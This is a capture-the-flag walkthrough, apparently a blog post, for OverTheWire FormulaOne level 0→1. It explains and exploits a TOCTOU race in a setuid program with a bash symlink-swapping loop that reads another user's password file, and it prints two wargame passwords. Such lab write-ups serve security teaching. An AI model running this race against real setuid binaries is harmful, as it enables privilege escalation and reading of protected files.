---
title: "OverTheWire FormulaOne — Level 0 → 1"
description: "A step by step tutorial for OverTheWire FormulaOne Level 0 → 1."
pubDate: "2025-08-14"
slug: "overTheWire-FormulaOne-Level-0-to-1"
category: "Pwn"
series: "formulaone"
seriesOrder: 1
difficulty: "Advanced"
tags: ["overthewire", "pwn", "suid", "sockets", "automation", "ssh"]
officialUrl: "https://overthewire.org/wargames/formulaone/formulaone1.html"
comments: true
readingTime: 2
---

## Login

We’ll start as **formulaone0** on the FormulaOne host.

```bash
ssh formulaone0@formulaone.labs.overthewire.org -p 2232
````

> At the time of writing I used the password from Level 0:
>
> `2w9lMSElHLSu6PigGsugLYdKiLV9BH84`
>
> (Passwords may rotate on the server—if yours differs, retrieve it using the Level 0 method.)

Once in, list the challenge directory:

```bash
ls -la /formulaone/
```

You should see binaries and sources like `formulaone1` and `formulaone1.c`.


---

## Task

Read the **password for user `formulaone1`** by exploiting the provided Level-1 program.

---

## A little bit of Theory

**Setuid (`s`) bit.**
`ls -l /formulaone/formulaone1` shows `-rwsr-x---`. The **`s`** on the owner’s execute bit means: when this binary runs, it executes **as user `formulaone1`** (the file owner), not as us.

**TOCTOU (Time-of-Check vs Time-of-Use).**
If a program **checks** your permission on a path (e.g., `access(path, R_OK)`) and later **uses** that path (e.g., `open(path, O_RDONLY)`), there’s a window to **swap** what the path points to (via a symlink), tricking it into opening a file you normally can’t read.

**Symlink swap.**
We’ll rapidly toggle a symlink between a benign file we can read and the **real password file**—aiming right between the program’s permission check and its open call.

---

## Code Reading

Open the source:

```bash
sed -n '1,200p' /formulaone/formulaone1.c
```

Key parts:

```c
if (access(argv[1], R_OK) < 0) return 1;   // check read access as *our* user
printf("Contents:\n");
int f = open(argv[1], O_RDONLY);           // then open the same path
if (f < 0) return 1;

while (read(f, &c, 1)) write(1, &c, 1);    // print contents
```

This behaves like a mini-`cat`: it **checks** you can read a file, then **opens** and prints it. Because it’s setuid, the **open** will run with `formulaone1`’s privileges—**if** we swap the target between the check and the open. That’s the TOCTOU bug.

---

## Solution

### 1) Prepare paths

```bash
# Work safely in /tmp
WORKDIR=$(mktemp -d)
cd "$WORKDIR"

# Files and targets
SYMLINK="$WORKDIR/exploit_symlink"
MY_FILE="$WORKDIR/my_file"
TARGET="/etc/formulaone_pass/formulaone1"
VULN="/formulaone/formulaone1"
OUT="$WORKDIR/out.txt"

# A benign file we can read
echo "hello from $USER" > "$MY_FILE"

# Start with our readable file
ln -sf "$MY_FILE" "$SYMLINK"
```

### 2) Race the check with a fast symlink swapper

```bash
# Rapidly swap where the symlink points (tiny sleep to yield CPU)
while true; do
  ln -sf "$MY_FILE" "$SYMLINK"
  ln -sf "$TARGET"  "$SYMLINK"
  sleep 0.0005
done &
SWAP_PID=$!
```

> If your shell doesn’t support sub-millisecond sleeps, try `sleep 0.001` or replace the line with:
>
> ```bash
> python3 - <<'PY'
> import os, time, sys
> symlink, myf, tgt = sys.argv[1], sys.argv[2], sys.argv[3]
> while True:
>     os.system(f"ln -sf {myf} {symlink}")
>     os.system(f"ln -sf {tgt} {symlink}")
>     time.sleep(0.0005)
> PY "$SYMLINK" "$MY_FILE" "$TARGET" &
> ```

### 3) Hammer the vulnerable binary and detect a leak

```bash
# Loop until the output looks like a password (alnum, length ≥12)
while true; do
  "$VULN" "$SYMLINK" > "$OUT" 2>/dev/null
  PASS=$(grep -oE '\b[a-zA-Z0-9]{12,64}\b' "$OUT" | head -1)
  if [ -n "$PASS" ]; then
    echo "Password found: $PASS"
    echo "Contents:"
    cat "$OUT"
    break
  fi
done

# Stop the swapper
kill "$SWAP_PID" 2>/dev/null
```

Typical success output:

> At the time of writing, the leaked password was:
>
> **`WUJPXwIoiBhedmDZceQ5DAUMq0JeI0eU`**
>
> (This changes occasionally—your result may differ.)

### 4) Move on to Level 1

```bash
ssh formulaone1@formulaone.labs.overthewire.org -p 2232
# password: <the string you found>
```

---

## Troubleshooting

* **No password after \~5–10s:** Increase the delay slightly (`sleep 0.001`) or run both loops longer. The race window is small and timing-dependent.
* **Permission denied running the binary:** Ensure you’re **logged in as `formulaone0`** and executing `/formulaone/formulaone1`.
* **Regex never matches:** Inspect `$OUT` to confirm you’re actually printing something; your symlink may not be swapping fast enough.

---

**Congrats 🎉** You exploited a classic **TOCTOU** race with a **setuid** binary and recovered the Level-1 password. On to the next!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

